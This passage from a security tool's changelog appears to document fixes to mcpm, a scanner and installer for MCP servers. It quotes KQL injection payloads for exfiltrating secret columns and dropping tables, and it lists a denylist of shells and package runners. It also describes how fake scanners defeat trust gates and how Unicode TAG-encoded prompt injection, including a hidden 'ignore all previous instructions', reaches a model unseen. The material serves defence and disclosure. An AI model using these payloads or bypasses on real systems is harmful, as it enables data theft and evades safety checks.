  schema, or resource identifier.** CVE-2026-33980 (pab1it0/adx-mcp-server) f-string-
  interpolates a `table_name` argument directly into a live KQL query with no escaping;
  the advisory's own PoC uses pipe re-scoping plus a trailing `//` comment
  (`... \| project Secret, Password \| take 100 //`) to exfiltrate columns, and a
  sibling PoC uses a newline + `.drop table` to destructively drop tables — through
  tools marketed as safe read-only metadata inspectors. Same key-first design as #50
  (the new detector, 15th catalog entry, shares its argument-tree walker with
  `shell-metachar-in-identifier-arg`): only tests the VALUE when the key canonicalizes
  to a schema/resource noun (table/column/field/collection/database/schema/index/view/
  dataset) or a scalar-id suffix, so a query-builder tool's own `query`/`filter`
  argument is never scanned. `name` alone stays excluded, same reasoning as #50.

  A pre-merge adversarial review (2 independent finder angles) converged on the same
  real bug before ship: the line-comment patterns (`--`, `//`) had no adjacent-context
  requirement, unlike the pipe and `.drop` patterns — so a `database`/`schema` key
  holding an ordinary connection-string URI (`mongodb://...`, `https://...`) or a
  version-suffixed name (`analytics--eu-west`) false-blocked. Fixed by anchoring both
  comment patterns to whitespace-or-start immediately before the marker, which clears
  both FP classes without weakening detection of the motivating CVE (still caught
  independently by the pipe+verb pattern).

  Same known gap as #50, not fixed here: no tag/base64 decode-and-rescan. Filed as part
  of TODOS #55.

  Closes TODOS #51.

- **`policy.blockOnScoreDrop` no longer trusts a native-evidence figure that could
  differ by which external scanner happened to be configured at lock time vs. check
  time.** `nativeTrustScore` (the #33 hard-floor figure) deliberately lets an
  external-only critical/high finding zero the `registryMeta` bucket — correct for a
  single point-in-time floor check. But the drop check compares that shape of figure
  across TWO different points in time, and whether the cap fired at each point depends
  on `MCPM_EXTERNAL_SCANNER`, which the same attacker controls independently at both.
  Reproduced: a real scanner reporting a critical at lock time zeroed `registryMeta`,
  lowering the locked baseline; a later fake clean scanner left it un-zeroed, masking a
  genuine native regression of up to 10 points. A new `dropCheckNativeScore` figure —
  distinct from, and used only in place of, `nativeTrustScore` for this ONE gate — is
  immune to it, and a new `TrustSnapshot.dropCheckNativeScore` lockfile field carries it
  forward from lock time.

  Found by adversarial review, before merge: the first cut trusted the new lockfile
  field outright, with no validation analogous to the existing `externalScanCredit`
  check — a lock edit reading an otherwise-ordinary `score` alongside
  `dropCheckNativeScore: 0` silently and permanently disarmed the drop check, less
  detectably than editing `score` directly (which is visible everywhere else the
  server is shown). Closed with a bound derived from the scorer's own bucket ceilings.

  Residual, same shape as #35's own launch: a lock written BEFORE this fix stays
  exposed to the bypass until the next `mcpm lock`.

  Closes TODOS #41.

### Changed

- **`mcpm audit` no longer calls every server `caution`.** A server that cleared every check
  mcpm actually ran now reads **`clean · not run`**. Measured over 748 live registry servers
  scored through the real scanner: **all 748 were `caution`** — the 3-level scale collapsed
  to one level across the entire public ecosystem, and no server mcpm audited could ever be
  green. The cause is that audit never runs a health check, so that bucket contributes a
  flat 15 of 30 — a constant, not evidence — and on real data the score only occupies 50–62
  of 80, leaving the verdict decided by the constant rather than by the server.

  **A relabel, not a re-score.** `score`, `maxPossible` and `level` are untouched, because
  each is load-bearing somewhere a relabel must not reach: `level` is in the lockfile enum
  and decides audit's exit code, and the absolute score is what `--min-trust` compares.
  Re-basing the arithmetic instead — the fix TODOS #43 proposed — would have moved absolute
  scores DOWN 15, breaking existing `--min-trust` scripts, while moving percentages UP,
  silently loosening `policy.minTrustScore`. The silent direction is the one nobody notices.

  The label is decided on the buckets that were actually MEASURED: health leaves both the
  numerator and the denominator, exactly the way the external-scanner bucket already does
  when it is not credited. Deliberately not "would it be safe if the health check had
  passed", which assumes a perfect result for the one thing nobody checked.

  **`clean` means the scan found nothing** — not merely that the measured buckets land in
  the top band. The first cut checked only the band, and on the same 748 servers that
  labelled 743 of them clean, 414 of which carry findings; `mcpm audit` prints a findings
  count in the next column, so those rows contradicted themselves. Both deduction-bearing
  buckets must be intact, external included: a caller-supplied scanner may not INFLATE
  mcpm's verdict (#33/#35), but it is free to make it worse. Final split on live data:
  **329 `clean · not run`, 419 `caution`** — the scale distinguishes something again,
  where before every server got the same word.

  A server whose health check really did run still reads `safe`, and the label is cyan
  rather than green because "found nothing" is weaker than "verified". Note what that
  demotes: an 82/100 server reaching `safe` **only** because a credited external scanner
  supplied 20 points now reads `clean · not run`, which is the perverse incentive #43 is
  named for.

  The same relabel is applied to **`install`, `update`, `outdated` and `why`**, all of which
  also score with `healthCheckPassed: null`. In `install` it also reaches the consent flow:
  a server with no findings used to print "CAUTION: this server has a moderate trust score"
  and ask for a caution-flavoured confirm on essentially every install, which is consent
  fatigue rather than a warning. It now says what was not checked and asks plainly —
  quieter, not silent.

  `audit --json` keeps `level` byte-identical and gains `healthCheckRun`; `outdated --json`
  keeps `latestLevel` and gains `latestLevelLabel`. Exit codes are unchanged, with a test
  pinning it.

- **`levelColor` matches case-insensitively.** `install`'s trust display passes
  `level.toUpperCase()`, which fell through to `default` and returned the string
  uncoloured — every trust level in the install flow has been printing monochrome.
  Uppercasing the result instead is not an option: it corrupts the escape sequence.

- **The pre-publish gate now proves the packed artifact on three Node majors, not one.**
  `publish.yml` packed the tarball, clean-installed it and smoke-ran the real binary — the
  strongest gate in the pipeline — but only on Node 24. The lowest supported major is where
  "we used an API that does not exist yet" bites and the newest is where a fresh
  incompatibility appears first, so 24 was arguably the least informative of the three.

  It is now a `dogfood` job matrixed over 22/24/26 that `publish` `needs:`, so a failing leg
  stops `pnpm publish` from ever running. `fail-fast: false`, because "26 is broken, 22 and
  24 are fine" is exactly the answer you want while deciding whether to cut a release.

  A separate **job** because neither inline shape works — not because it is faster. A step
  cannot carry `strategy.matrix`, so three majors inside `publish` would run serially; and
  matrixing the `publish` job itself would run `pnpm publish` three times, which is fatal
  rather than slow. The cost is real and is paid deliberately: measured over the last four
  releases the inline gate was 11–13s of a 62–80s publish job, and the new job adds a
  bootstrap ahead of publish, taking the release critical path from roughly 75s to 95s.

  The single-major copy inside `publish` is gone rather than kept alongside: with 24 in the
  matrix it was the same gate on the same commit twice. What is given up is nothing that
  existed — the smoked pack was never the published one, because `pnpm publish` re-packs
  from source regardless.

  Each leg reaches its major's LATEST minor, not the declared floor: `setup-node` with `22`
  resolves the newest 22.x, so an API added after 22.22.2 is still untested here. The
  dependency-floor half of that class stays covered by `engines-invariant.test.ts`, which
  reads the dependency tree and so does not care which Node runs it.

  Verified before merge rather than on the next release, since `publish.yml` triggers only
  on a `v*` tag and cannot otherwise be exercised without publishing: the job body was
  sliced out of `publish.yml` programmatically into a temporary push-triggered workflow —
  with exactly one line changed, the tag-derived `npm pkg set version`, which a branch push
  has no tag to satisfy. All three legs packed from source, installed under
  `--engine-strict` and passed all eight smoke assertions. Pack-from-source on 22 and 26 had
  never run in CI before: `dogfood.yml` only runs published mode, and the v0.30.0 checks on
  those majors were run on a laptop.

  Partly closes TODOS #47; the publish path still typechecks only against the pinned
  `@types/node`, which is tracked there.

- **The release gate's Node matrix is now guarded against drift.** It was a third hand-synced
  copy of the major list, after `engines.node` and `ci.yml`, and the only test that reads a
  workflow read `ci.yml` exclusively — so narrowing the gate back to `[24]` left all 2443
  tests green while the strongest gate in the pipeline silently stopped covering two
  supported majors. Only that direction is silent: widening it to an *unsupported* major
  already fails at release time, because the dogfood installs under `--engine-strict`.

  Asserted equal to `ci.yml`'s matrix rather than to "every major `engines.node` admits" —
  the range ends in an open-ended `>=26.0.0`, so the admitted set is unbounded and no fixed
  matrix can satisfy it. `ci.yml` is the satisfiable anchor, and it is already checked
  against `engines.node`. A new major still has to be added by hand when one ships.

## [0.30.0] - 2026-08-17

### Fixed

- **The release dogfood no longer runs against your real MCP config, and can run
  somewhere that is not your laptop.** `scripts/dogfood-release.sh` sandboxed the
  install directory but then ran the binary with the real `$HOME`, so `mcpm doctor`
  read the maintainer's actual client configs and `~/.mcpm` — reporting one machine's
  setup as if it were a property of the artifact. The smoke run now uses a throwaway
  `$HOME`, the same trick `dogfood-confine.sh` already used and for the same reason
  (every mcpm path derives from `os.homedir()`). Set *after* build/pack/install, since
  pnpm's store and npm's cache also live under `$HOME`.

  The script also accepts `MCPM_DOGFOOD_SPEC` to smoke an **already-published** version
  instead of packing from source — no build, no pnpm. A new on-demand `Dogfood`
  workflow drives exactly that across Node 22/24/26 plus macOS, so a release can be
  verified without a conforming Node installed locally, and a machine outside
  `engines.node` is no longer a blocker. Deliberately the same script as the publish
  gate: a second copy of the smoke suite would drift, and "we dogfooded it" would come
  to mean two different things. Partly closes TODOS #47.

- **A trust threshold higher than mcpm can award now says so, instead of refusing
  every server forever.** Every score gate in the product is evaluated BEFORE the
  health check runs (`healthCheckPassed: null`) and mcpm never reads a download
  count, so 18 of the 80 native points are unreachable at gate time. A flawless
  server tops out at **62/80**. `mcpm install --min-trust 63` therefore refused
  every server in the registry, forever, while the message read
  `Trust score 62/80 is below the required minimum of 63` — blaming the server and
  sending you to look for a better one. `policy.minTrustScore` failed the same way
  on `mcpm up`, and the MCP install gate failed worst of all: it scores with
  `hasExternalScanner: false` unconditionally, so an agent asking for a
  natural-sounding `minTrustScore: 70` got a blanket rejection whose honest reading
  is "the MCP ecosystem is unsafe", with no human in the loop to notice the
  threshold was impossible.

  All **five** gates — `audit --fix --min-trust` (which had the only guard, from
  TODOS #42), `install --min-trust`, `policy.minTrustScore`, the MCP install floor,
  and `mcpm_setup`'s pre-filter — now share one `maxAchievableBeforeHealthCheck()`
  exported from `scanner/trust-score.ts`, replacing `audit`'s private copy of the
  replayed-inputs literal. An unsatisfiable threshold is refused by naming the ceiling
  and why it exists. Nothing that previously installed is now refused: both branches
  already refused, so this changes the diagnosis, not the outcome.

  `mcpm_setup` was the fifth and it was nearly missed: it does not forward its
  threshold to the install gate (forwarding would let a caller-supplied `30` LOWER the
  enforcing gate), so the install guard could never fire from that path. It is also the
  worst place to omit — every keyword reports its best match as "below minimum", and an
  agent reading a blanket rejection concludes the ecosystem is unsafe.

  Every refusal that HAS a scored server in hand recommends the score that server
  **actually reached**, never the model ceiling. `audit`'s sibling guard already did this
  and says why: a threshold above what was observed refuses "for what audit cannot measure
  rather than for their evidence" — and recommending 62 would itself be unsatisfiable for
  any npm server, producing a second refusal. `mcpm_setup` is the one gate that cannot
  follow the rule: it is a pre-filter that fires **before** the keyword search runs, so no
  server has been scored yet and the ceiling is the only number it can name. That is a
  property of where the gate sits, not an oversight — but it does mean an agent handed
  `62` there can still hit a second refusal on an all-npm stack.

  `policy.minTrustScore`'s reason is scoped to servers scored the way that one was, not
  to the whole stack, because crediting is decided per server and a mixed-credit run
  legitimately contains both ceilings; it also stops prescribing an edit to a committed,
  team-shared threshold on the strength of one machine's scanner.

  **`--min-trust` and `policy.minTrustScore` are the same idea in different UNITS**,
  which is the trap here. On mcpm-native evidence the absolute gates are unsatisfiable
  above **62** and the policy gate — a PERCENTAGE — above **78**; where the external
  scanner bucket is CREDITED both ceilings rise, to 82/100 and 82%, and each guard picks
  its ceiling from the score in front of it rather than assuming one. 78 and not 77.5, because
  `toPct` rounds and a flawless 62/80 reports as 78, so 78 passes and 79 is the
  first impossible value. The ceiling is put through the same `toPct` as the score
  it is compared against, so the boundary is exact by construction rather than by
  two hand-computed constants agreeing.

  `install --json` gains a distinct `min_trust_unsatisfiable` error code carrying
  `ceiling` and `maxPossible` (the `--json` shape is UNSTABLE per `docs/CONTRACTS.md`).
  Residual, unchanged: 62 is reachable only by a pypi/oci server — every npm package
  draws one `low` `install-script` finding for the `npx -y` launcher class, capping a
  clean npm server at 60 — so `--min-trust 61..62` stays unsatisfiable for an all-npm
  stack. Stated rather than papered over.

### Changed

- **Dependency backlog cleared, including a `chalk` major.** `chalk` 5.6.2 → **6.0.0**,
  `@modelcontextprotocol/sdk` 1.29.0 → 1.30.0, `@sigstore/verify` 4.1.0 → 4.1.2,
  `@types/semver` 7.7.1 → 7.8.0, and the SHA-pinned `pnpm/action-setup` → v6.0.10.

  `chalk` 6 is a major for two reasons that both land on this project. It raises
  `engines.node` to `>=22` — already satisfied since #168 set the floor at 22.22.2 —
  and it drops the `main` field, so the package resolves through `exports` only. mcpm
  imports nothing but the default export, so the type surface is unaffected (the named
  exports it removed from the declaration file were re-added with narrower types), but
  an exports-only dependency is exactly the class of change that passes every source
  test and then fails on a clean install of the packed tarball.

  CI does not run the release dogfood — only `publish.yml` does — so that break would
  have surfaced at publish time. The packed artifact was therefore dogfooded before
  merge on both ends of the supported range: Node 22.23.2, the oldest major (whose
  declared floor is 22.22.2 — that is where "we used an API that does not exist yet"
  bites), and 26.7.0, the newest (where a fresh incompatibility appears first). Both
  clean-install and smoke green. This is TODOS #47 gap 2 paid manually for one PR; the
  gap itself is unchanged.

## [0.29.1] - 2026-08-15

### Fixed

- **The type layer now covers every Node major CI builds on.** `@types/node` is
  pinned to the `engines.node` floor (22), so `tsc` described Node 22's API on
  every CI leg — including the legs running 24 and 26, and anything whose
  signature CHANGED in a later major went unchecked. Three WebCrypto call sites
  in `src/store/keychain.ts` had already drifted: `@types/node@25` narrowed
  `BufferSource` to reject views over a `SharedArrayBuffer`, and a bare `Buffer`
  or `Uint8Array` annotation defaults to `ArrayBufferLike`, which includes one.

  The values were never wrong — `randomBytes()` and `Buffer.from(hex, "hex")`
  are both `ArrayBuffer`-backed — only the annotations were wider than the
  values, so the fix is `Buffer<ArrayBuffer>` / `Uint8Array<ArrayBuffer>` along
  the master-key chain. Nothing runtime changes; the existing round-trip,
  migration and legacy-decrypt tests for both schemes are the evidence.

  CI now re-runs the typecheck on each matrix leg against `@types/node` for that
  leg's own Node, so the matrix stays the single source of which majors get
  checked. Measured, not assumed: with the annotations reverted the tree
  typechecks clean under `@types/node` 22 **and** 24 and fails under 25 and 26 —
  so a guard pinned at or below 24 would have missed it, and no fixed pin stays
  the right guess as the matrix moves. The per-leg re-run is the forward-looking
  form. Scope is the compiled sources: `tsconfig.json` excludes `**/*.test.ts`,
  and bringing the test tree under `tsc` surfaces pre-existing unrelated errors,
  so that stays out.

  The pin stays at 22 on purpose — it is what stops `tsc` accepting an API a
  Node 22 user would not have, and raising it would trade a silent type-level
  gap for a silent runtime one. The `dependabot.yml` comment claiming
  `@types/node@26` breaks `tsc --noEmit` is corrected: the tree typechecks clean
  against 22, 24, 25 and 26. Its TypeScript claim is reworded but NOT
  re-measured — it named 6.x, while npm `latest` has moved to 7.x, so the
  deferred migration is now 5.9 → 7. An attempt to measure it here installed
  TypeScript 7 and produced 364 `cannot find name 'process'` errors, which is a
  broken harness rather than a result, so the major stays held.

- **`engines.node` now matches what the dependencies actually require.** The
  declared range was `>=22.9.0`, but four direct runtime dependencies —
  `@sigstore/bundle` and `@sigstore/verify` (`^22.22.2 || ^24.15.0 || >=26.0.0`),
  `@inquirer/prompts` (`>=23.5.0 || ^22.13.0 || ^20.17.0`) and `commander`
  (`>=22.12.0`) — require more, 20 packages across the transitive closure.
  Anyone installing on Node 22.9–22.22.1, 24.0–24.14, 23.x or 25.x got
  `EBADENGINE` warnings, and a hard install failure under `engine-strict=true`.
  The range is now `^22.22.2 || ^24.15.0 || >=26.0.0`, the exact intersection.

  The declaration was never correct: v0.23.0 set `>=22.9.0` to match
  `@sigstore/bundle@4`, but `commander@15` and `@inquirer/prompts@8.5.2` were
  already in the lockfile that day and both required more. The
  `@sigstore/bundle@4 → @5` bump five days later widened the gap — raising the
  22.x floor to 22.22.2 and newly excluding 23.x, 24.0–24.14 and 25.x — it did
  not create it.

  CI could not catch it: the matrix is `[22, 24, 26]` and `setup-node` resolves
  the latest minor of each, which satisfies the dependency ranges, so the
  declared **floor** is never the Node that runs. A new
  `engines-invariant.test.ts` checks the declaration against the installed
  dependency tree directly, independent of the Node executing the suite.

  `scripts/dogfood-release.sh` now passes `--engine-strict`. Its header already
  claimed a broken artifact with "an engines mismatch" could never reach npm,
  but the install line discarded npm's warning, so the gate could not perform
  the check it advertised.

  If you are on an excluded Node, upgrade within your major (22.22.2+, 24.15.0+)
  or move to 26. Nothing about mcpm's behaviour changed — only the honesty of
  what it claims to support.

## [0.29.0] - 2026-08-13

> Upgrade note: if you use `policy.blockOnScoreDrop` AND locked with a working
> `MCPM_EXTERNAL_SCANNER` on v0.28.0, that lock predates the `externalScanCredit` field and
> its native baseline cannot be recovered exactly, so `up` compares against a conservative
> upper bound and may block servers that have not changed. Run `mcpm lock` once to record an
> exact baseline. Tracked as TODOS #44.

### Added

- **`mcpm audit` exits `2` when the invocation itself cannot be satisfied**, keeping
  its documented exit `1` ("a server is risky") meaningful to CI. Previously an
  impossible `--min-trust` and a genuinely risky server were indistinguishable by exit
  code. Scoped to four refusals — `--min-trust` above the achievable ceiling, `--fix
  --json` without `--yes`, `--min-trust` without `--fix`, and `--sarif` with `--fix`;
  Commander's own argument-parse failures still exit `1`. `docs/CONTRACTS.md` permits
  adding codes but never repurposing them.

### Fixed

- **`mcpm audit --sarif --fix` is now refused instead of silently dropping `--fix`.**
  The SARIF branch returns before the fix step, so that combination never removed
  anything while appearing to have been accepted.
- **`mcpm install --min-trust` reported the wrong denominator.** The abort message
  hardcoded `/100`, but a score is out of **80** unless the external-scanner bucket was
  credited — the default. A flawless 62/80 (77.5%) server read as "62/100", pointing
  the user at the server rather than at a threshold the command cannot satisfy. The
  `--json` error gained `maxPossible` for the same reason.

### Removed

- **`mcpm outdated` no longer reports a "trust score regression" (TODOS #35 sibling).**
  It compared a number frozen in `servers.json` against a freshly computed one, and
  the two were never comparable — every writer of the stored number used different
  inputs. Measured against a fresh comparand of **60** on a server that had **not
  changed**: `mcpm install` with an external scanner stored **80** (a permanent false
  regression on every run, forever), `mcpm import` stored **53** because it scores with
  empty registry metadata (so a genuine 7-point degradation was silently *masked*, and
  phantom "improvements" were shown), and `mcpm update` stored **nothing at all** — it
  rebuilds the store record without the field, which had already killed the check
  outright for every updated server. Only one configuration was ever correct:
  CLI-installed, no external scanner, never updated, past the release-age cooldown.

  `outdated` keeps what it can compute honestly — the version-drift line, with the
  latest version's freshly-scanned trust level. Use **`mcpm audit`** for degradation:
  it re-scans every installed server against the current registry entry and reports the
  finding itself — score, level and a finding count in the table, with severity, message
  and location under `--json`/`--sarif` — plus an exit code. That is strictly more than
  a delta integer conveyed.

  `outdated --json` drops `trustRegression` and `installedTrustScore` (this shape is
  documented UNSTABLE in `docs/CONTRACTS.md`; only `sync --json` is frozen).
  `InstalledServer.trustScore` is removed from the store along with its two writers, so
  the number cannot be silently resurrected — an existing `servers.json` carrying the
  key still parses, and the stale value is ignored. It is not actively scrubbed: the
  store rewrites records verbatim, so the dead key survives on disk until that server
  is next updated or reinstalled. That is inert, and deliberately preferred to having
  the shared read path discard fields it does not recognise, which would make an older
  binary silently destroy data written by a newer one.

### Security

- **A committed `mcpm-lock.yaml` can no longer steer `policy.blockOnScoreDrop` through
  its recorded external-scanner credit.** The lock lives in the user's own repository
  and has no integrity sidecar, and the new `externalScanCredit` field was read back
  with only a lower clamp — so `externalScanCredit: 999` on an untouched `score: 82`
  snapshot recovered a baseline of 0%, after which no current score could ever be
  "below" it and the rug-pull tripwire was dead, while `score` and `level` stayed
  pristine in the diff a reviewer reads. A negative value inflated the baseline past
  100% instead, blocking every server until a re-lock. Subtler and more plausible than
  either: a credit that is individually in range (`20`) added to a snapshot whose
  denominator was never widened (`maxPossible: 80`) dropped the baseline from 78% to 53%
  and turned a block into a pass — `lock` cannot write that combination, since it records
  `breakdown.externalScan`, which the scorer zeroes whenever it did not credit the
  bucket, so rejecting it costs no false positives. A credit outside the range the
  running version can interpret is now treated as if the field were absent (falling to
  the conservative upper bound) rather than clamped into range, and every recovery path
  exits through one clamp — `score` and `maxPossible` are themselves unbounded, so a
  lock reading `score: 250` previously reported "dropped from 288%". The bound is
  enforced in `stack/policy.ts`, deliberately not in the schema: `parseLockFile`
  whole-file `safeParse`s and throws, so a schema `.max()` would brick
  `up`/`verify`/`diff` over an otherwise-fine lock.

- **`policy.blockOnScoreDrop` no longer trusts an unverifiable external scanner
  (TODOS #35).** The rug-pull tripwire compared raw trust-score percentages, and
  crediting the external-scanner bucket moves the denominator 80 → 100 — inflating
  the percentage for any native score below 80. A caller-supplied
  `MCPM_EXTERNAL_SCANNER` printing `{"findings":[]}` could therefore mask a genuine
  native score drop (reproduced: native evidence falling 75% → 69% passed with a
  fake scanner). The check now compares mcpm-**native** evidence on both sides — the
  same rule the hard trust floor already applied (#33). Lock snapshots record an
  `externalScanCredit` field so the locked native baseline is recoverable; pre-#35
  locks written with a scanner credited are compared against a conservative upper
  bound on their native figure rather than raw — the raw-comparison fallback was
  removed outright, because it failed OPEN on a genuine native drop. `minTrustScore`
  and `--min-trust` are unchanged — a human threshold on the user's own machine.
  The sibling `audit --fix` comparison was investigated and deliberately left on
  the raw score (TODOS #35); `outdated` is tracked separately.
- **`mcpm audit --fix --min-trust` above the achievable ceiling no longer proposes
  your entire stack for removal (TODOS #42).** Pre-existing. `--min-trust` accepts
  0–100, but `audit` never executes servers, so the health check never runs (15 of
  30 points) and no download count is read (registry metadata caps at 7 of 10): a
  **flawless** server — zero findings, active status, years-old publish date — tops
  out at 62/80. Any threshold above that put every installed server below it by
  construction. Measured on three zero-finding servers: `--min-trust 62` removed
  0 of 3, `--min-trust 63` removed 3 of 3. This was not merely a confusing prompt —
  `--fix --json` is forced to `--yes` and suppresses the candidate list, and the
  config `.bak` is written once per file lifetime rather than per removal, so a
  scripted run deleted every server entry (and its plaintext `env` values) with
  nothing to restore from. `audit --fix` now refuses a threshold above the highest
  score it can produce for **every** server in the run — after the scan, before
  anything is removed. The ceiling is derived from the scorer rather than hardcoded
  and tracks whether an external scanner is credited (62 native, 82 credited).

  It reduces with `Math.min`, not `Math.max`. Crediting is decided per server, so a
  half-working scanner yields a mixed run, and taking the best server's ceiling let a
  threshold in 63..82 through — deleting the servers whose scan errored, whose
  evidence was flawless. A scanner error means the scanner is absent, which is a
  statement about the scanner, not the server. Refusing the whole run deletes nothing,
  the only safe direction on the CLI's single destructive score gate.

  Two residuals are documented rather than hidden: 62 is reachable only by a pypi/oci
  server (every npm package draws one `low` for the `npx -y` launcher class, capping a
  clean npm server at 60, so `--min-trust 61..62` is unsatisfiable for an all-npm
  stack), and a server that is unverified or published within 30 days tops out lower
  still — that one is the registry-metadata bucket working as designed.
- **`mcpm lock` no longer destroys a stack file that is not named `*.yaml`.**
  Pre-existing since v0.3.0: the lock path came from an anchored, case-sensitive
  `/\.yaml$/` replace, so `mcpm lock -f mcpm.yml` (also `.YAML`, or an
  extensionless path) derived a lock path identical to the stack path and wrote the
  generated lock **over the user's own server declarations**, reporting success and
  exiting 0. Path derivation is now one shared `lockPathFor()` used by
  `lock`/`up`/`verify`/`diff`, which inserts `-lock` *before* the extension and
  preserves it — `mcpm.yaml` -> `mcpm-lock.yaml` (unchanged, so no lock file on disk
  moves), `mcpm.yml` -> `mcpm-lock.yml`, an extensionless `stack` -> `stack-lock`.
  A first cut instead stripped any yaml extension and appended a fixed `-lock.yaml`;
  that cured the self-overwrite but was **not injective**, so `mcpm.yaml`,
  `mcpm.yml` and `mcpm.YAML` in one directory all mapped onto a single
  `mcpm-lock.yaml` and locking one silently overwrote another's trust snapshots and
  Sigstore provenance baselines. Preserving the extension makes the map invertible,
  and therefore injective. Never released in the stripping form.

## [0.28.0] - 2026-08-05

### Security

- **The tier-2 external scanner was both dead and an unclaimed-name
  fetch-and-execute vector.** Every version of mcpm up to this one probed for the
  optional external scanner by running `npx @invariantlabs/mcp-scan --version`.
  That package does not exist on npm — it returns 404, and the entire
  `@invariantlabs` scope is unregistered. Two consequences, one embarrassing and
  one serious:

  - `checkScannerAvailable()` could never resolve that name from the public npm
    registry, so tier 2 in practice never ran. The README, architecture docs, and
    project notes all claimed mcpm "wraps MCP-Scan"; it did not. Trust scores were
    **not** inflated by this — an absent external scanner already drops the
    bucket from `maxPossible` (80 instead of 100) rather than scoring it as a
    failure — so scores you have seen remain valid.
  - Anyone who registered that unclaimed scope would have had mcpm download and
    execute their code on every `mcpm audit`. Fetching and running an unowned
    package name at audit time is the supply-chain shape mcpm exists to flag.

  **mcpm no longer fetches a scanner, at all.** Tier 2 is now opt-in: set
  `MCPM_EXTERNAL_SCANNER` to the path or name of a scanner already installed on
  the machine, which mcpm invokes as `<scanner> --json <server-name>`. When the
  variable is unset — the default — no subprocess is spawned. Package runners and
  shells (`npx`, `pnpx`, `bunx`, `uvx`, `pipx`, `pip`, `npm`, `pnpm`, `yarn`,
  `bun`, `deno`, `docker`, `podman`, `sh`, `bash`, …) are refused by basename,
  insensitive to case, path, and executable or script suffix (`.exe`, `.cmd`,
  `.bat`, `.ps1`, `.js`, `.cjs`, `.mjs`), and including a runner's `-cli`
  entrypoint or a symlink pointing at one. That denylist
  is a regression guard against a pasted `npx …` recipe or a future mcpm default
  drifting back toward one. Be clear on its worth: it is a **footgun guard, not an
  attacker boundary**, since whoever can set this variable can usually set `PATH`
  or drop a file too. The load-bearing changes are that the unowned package name
  is gone and that an unset variable spawns nothing at all.

  Two further hardening steps came out of reviewing the above:

  - **An unverified scanner no longer earns trust points.** Because the variable
    names an arbitrary executable, any binary that merely exits 0 (`/bin/true`)
    would have made the scanner "available", returned no findings, and silently
    banked the full 20-point external bucket — adding 20 to the **raw** score
    that `mcpm install --min-trust` and the MCP `HARD_TRUST_FLOOR` compare
    against. That floor is documented as one no caller-supplied value can lower,
    and an environment variable is caller-supplied. The bucket is now credited
    only when the scanner returns a result mcpm could actually read, and a
    scanner that fails is treated as **absent** (bucket leaves `maxPossible`)
    rather than as a failing scan. Note the honest comparison: that is "no worse
    than having no scanner", not "no change" — if you were scoring against a
    working scanner and it breaks, those points do go away, and a raw
    `--min-trust` gate will see the drop. The gate stops accidental inflation
    (`/bin/true`, a typo, a scanner that broke); it cannot stop someone who
    deliberately points the variable at a script printing `{"findings": []}`,
    because mcpm cannot verify an arbitrary executable did any work.
  - **A misconfigured scanner is no longer silent.** Previously a refused,
    typo'd, or unrunnable command was indistinguishable from having no scanner,
    so the user was told to "set `MCPM_EXTERNAL_SCANNER`" — the variable they had
    just set. mcpm now writes to stderr once per process, both when a value is
    refused and when a configured scanner cannot be run at all. Paths containing
    spaces (`C:\Program Files\…`, `/opt/npm scanner/bin/…`) are accepted rather
    than mistaken for a command line; a pasted `npx some-pkg` is looked up as one
    literal filename, which does not exist, and is reported as unrunnable —
    `execFile` never splits on whitespace, so it is not an argument vector.

  mcpm deliberately does **not** auto-detect a replacement. Invariant Labs'
  mcp-scan is distributed on PyPI (and has been a redirect package for
  `snyk-agent-scan` since 2026-03), never on npm, and its CLI scans client config
  files rather than registry server names — so it is not a drop-in for this
  seam. The unscoped npm `mcp-scan` is an unrelated third-party product. Wiring a
  real scanner is tracked as follow-up work rather than assumed.

- **An unverifiable external scanner can no longer clear the MCP trust floor.**
  Follow-on from the bullet above. The MCP server surface enforces a hard trust
  floor of 25 that no caller-supplied value may lower, protecting the path where
  an AI agent installs with no human in the loop. It compared the **raw** trust
  score — which includes the 20-point external-scanner bucket. Since
  `MCPM_EXTERNAL_SCANNER` names an arbitrary executable, those points are
  caller-supplied too, and the previous release's fix cannot reach the deliberate
  case: mcpm has no way to tell a real clean scan from a two-line script that
  prints `{"findings": []}`. Reproduced end to end — a server with two critical
  static findings and no health check scores 15 and is blocked; with such a
  script configured it scores 35 and `mcpm_up` installed it.

  Both floor gates (`mcpm_install` and `mcpm_up`) now compare mcpm's own
  evidence: health check + static scan + registry metadata, out of 80. The
  exclusion is **one-directional by design** — only the bucket's credit is
  removed, so every penalty an external finding carries outside that bucket
  (chiefly the critical/high cap on registry metadata) still lands. A scanner
  reporting a critical can still push a server *down* through the floor; it can
  no longer push one *up* through it.

  **This is a real behaviour change if you run a genuine external scanner:** its
  20 points stop counting toward that floor, so a server sitting just above 25 on
  scanner credit alone will now be refused on the MCP path. That is the intended
  trade — mcpm cannot distinguish your scanner from the fake one. Your own
  `mcpm install --min-trust` threshold and a stack file's `policy.minTrustScore`
  are deliberately **unchanged**: there the same person picks both the threshold
  and the scanner, so there is no untrusted caller to defend against. Blocked
  installs now report the figure actually compared and why it differs from the
  score shown elsewhere.

- **Unicode TAG-block payloads are now decoded and re-scanned on every carrier.**
  "ASCII smuggling" (arXiv 2607.05744) writes a payload in U+E0000–U+E007F, a
  shadow copy of printable ASCII that renders as nothing but is readable by a
  model. Adding fixtures for it exposed a detection **hole**, not merely a
  false-positive risk: normalization strips TAG characters *before* matching, so
  a fully encoded phrase was **erased** rather than revealed, and hidden-character
  presence detection runs on tool metadata only. On every other carrier such a
  payload scored zero findings — `tool_response`, `tool_call_args`,
  `resource_content`, `prompt_content`, `structuredContent`, and
  `sampling_prompt`.

  The last one is the serious case. `sampling_prompt` is the guard's only
  block-tier path that replies to the server, and it was bypassable: a wallet
  seed-phrase solicitation blocked in plain text and **passed** when TAG-encoded
  behind an innocuous sentence. The exploitable direction is
  `sampling/createMessage`, where the concealed text goes to the *model* — a
  model that decodes tag codepoints reads an instruction no human reviewer can
  see. (For `elicitation/create` the message renders to the user, so a fully
  encoded payload is invisible to the victim too and phishes nobody, unless the
  client normalizes tag characters when rendering.)

  The guard now decodes TAG characters back to ASCII **in place** — keeping the
  surrounding visible text exactly where it is — and re-runs the carrier's own
  signatures, so a concealed payload is judged by what it says: the seed-phrase
  case blocks via `credential-phishing-wallet-solicitation` with the error routed
  back to the server. In place is the load-bearing part. The engine already scans
  a visible-only view (normalization strips tag characters, which catches them
  used as invisible word separators); adding a tag-only view would have created
  two disjoint projections with a gap between them, and
  `"Report done. ig" + TAG("nore all previous instru") + "ctions…"` sits in that
  gap — a complete instruction to any model that decodes tag codepoints, invisible
  to both projections. Decoding in place is the view the model actually reads, so
  an interleaved payload matches while two unrelated tag runs stay unrelated.
  Unlike base64-decoded findings,
